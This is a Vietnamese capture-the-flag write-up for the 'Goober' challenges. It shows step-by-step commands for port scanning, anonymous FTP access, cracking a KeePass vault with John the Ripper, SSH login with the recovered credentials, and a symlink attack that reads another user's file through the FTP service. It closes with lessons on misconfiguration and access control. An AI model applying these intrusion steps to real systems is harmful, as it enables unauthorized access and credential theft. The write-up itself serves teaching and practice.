# WRITE-UP: GOOBER 1 & 2 (FULLPWN)

**Target IP:** `23.179.17.69`

---

## PHẦN 1: GOOBER 1 - THÂM NHẬP (INITIAL ACCESS)

### 1. Thu thập thông tin (Enumeration)
Bắt đầu bằng việc quét cổng để xác định các dịch vụ đang chạy:
```bash
nmap -p- --min-rate 1000 23.179.17.69
```
*   **Kết quả:** Cổng **22 (SSH)** và cổng lạ **10921 (TCP)** đang mở.

Quét chi tiết cổng 10921:
```bash
nmap -sV -sC -p 10921 23.179.17.69
```
*   **Dịch vụ:** `uftpd (2.9)`.
*   **Cấu hình:** Cho phép đăng nhập ẩn danh (**Anonymous login allowed**).

### 2. Khai thác FTP & Bẻ khóa (Exploitation)
Truy cập FTP ẩn danh để xem các tệp tin có sẵn:
```bash
curl -s --user anonymous: ftp://23.179.17.69:10921/
```
*   Phát hiện file: **`vault.kdbx`** (Cơ sở dữ liệu mật khẩu KeePass).

Tải file về máy cá nhân:
```bash
curl -O --user anonymous: ftp://23.179.17.69:10921/vault.kdbx
```

Sử dụng bộ công cụ **John the Ripper** để bẻ khóa mật khẩu Master của file vault:
```bash
keepass2john vault.kdbx > vault.hash
john --wordlist=rockyou.txt vault.hash
```
*   **Mật khẩu tìm được:** `winter`

### 3. Tìm Flag 1
Sử dụng `keepassxc-cli` để liệt kê các mục trong vault:
```bash
keepassxc-cli ls vault.kdbx
keepassxc-cli show -s vault.kdbx login
```
*   **Flag 1:** `CIT{ftp_d33z_nut$}`
*   **Thông tin SSH:** User: `greg` | Pass: `DXIjeNZC8Tf2SrjtRaWg1h4SZl5DZk6G`

---

## PHẦN 2: GOOBER 2 - LEO THANG ĐẶC QUYỀN (PRIVILEGE ESCALATION)

### 1. Thâm nhập hệ thống (Lateral Movement)
Sử dụng thông tin vừa tìm được để đăng nhập vào server qua SSH:
```bash
ssh greg@23.179.17.69
```

### 2. Kiểm tra quyền hạn (Internal Enumeration)
Kiểm tra thông tin user và quyền hạn:
```bash
id
```
*   **Kết quả:** `uid=1002(greg) gid=1002(greg) groups=1002(greg),4(adm),100(users)`
*   **Nhận định:** `greg` thuộc nhóm **`users`** và **`adm`**.

Kiểm tra thư mục FTP trên hệ thống:
```bash
ls -ld /srv/ftp
```
*   **Kết quả:** `dr-xrwxr-x 2 ftp users ...` -> Nhóm `users` có quyền **Ghi (Write)** vào thư mục này.

Kiểm tra tiến trình đang chạy:
```bash
ps aux | grep uftpd
```
*   **Kết quả:** Dịch vụ `uftpd` đang chạy dưới quyền user **`jimbo`**.

### 3. Khai thác Symlink Attack (Exploitation)
Dựa trên phân tích:
1.  User `greg` có quyền ghi vào `/srv/ftp`.
2.  Dịch vụ FTP (`uftpd`) đang phục vụ file từ `/srv/ftp` và chạy dưới quyền `jimbo`.
3.  `jimbo` có quyền đọc file flag của chính mình (`/home/jimbo/flag2.txt`), trong khi `greg` thì không.

**Kịch bản tấn công:** Tạo một Liên kết tượng trưng (Symbolic Link) trong thư mục FTP trỏ đến file flag nhạy cảm. Khi truy cập qua FTP, dịch vụ sẽ "đi theo" liên kết này bằng quyền của `jimbo` và trả về nội dung file.

Thực hiện trên SSH:
```bash
# Tạo liên kết trỏ đến file flag của jimbo
ln -s /home/jimbo/flag2.txt /srv/ftp/flag_magic

# Dùng curl kết nối tới chính localhost qua cổng FTP 10921 để đọc link vừa tạo
curl ftp://127.0.0.1:10921/flag_magic
```

*   **Kết quả:** Hệ thống trả về nội dung file flag của `jimbo`.
*   **Flag 2:** `CIT{Br41n_bLa$t3R}`

---

## TỔNG KẾT BÀI HỌC
1.  **Goober 1:** Bài học về việc cấu hình sai dịch vụ (Anonymous FTP) và việc sử dụng mật khẩu yếu cho các file lưu trữ quan trọng (KeePass).
2.  **Goober 2:** Bài học về **Broken Access Control**. Việc cho phép người dùng bình thường ghi vào thư mục gốc của một dịch vụ chạy quyền cao hơn là một lỗ hổng nghiêm trọng, cho phép thực hiện các cuộc tấn công Symlink để đọc file trái phép.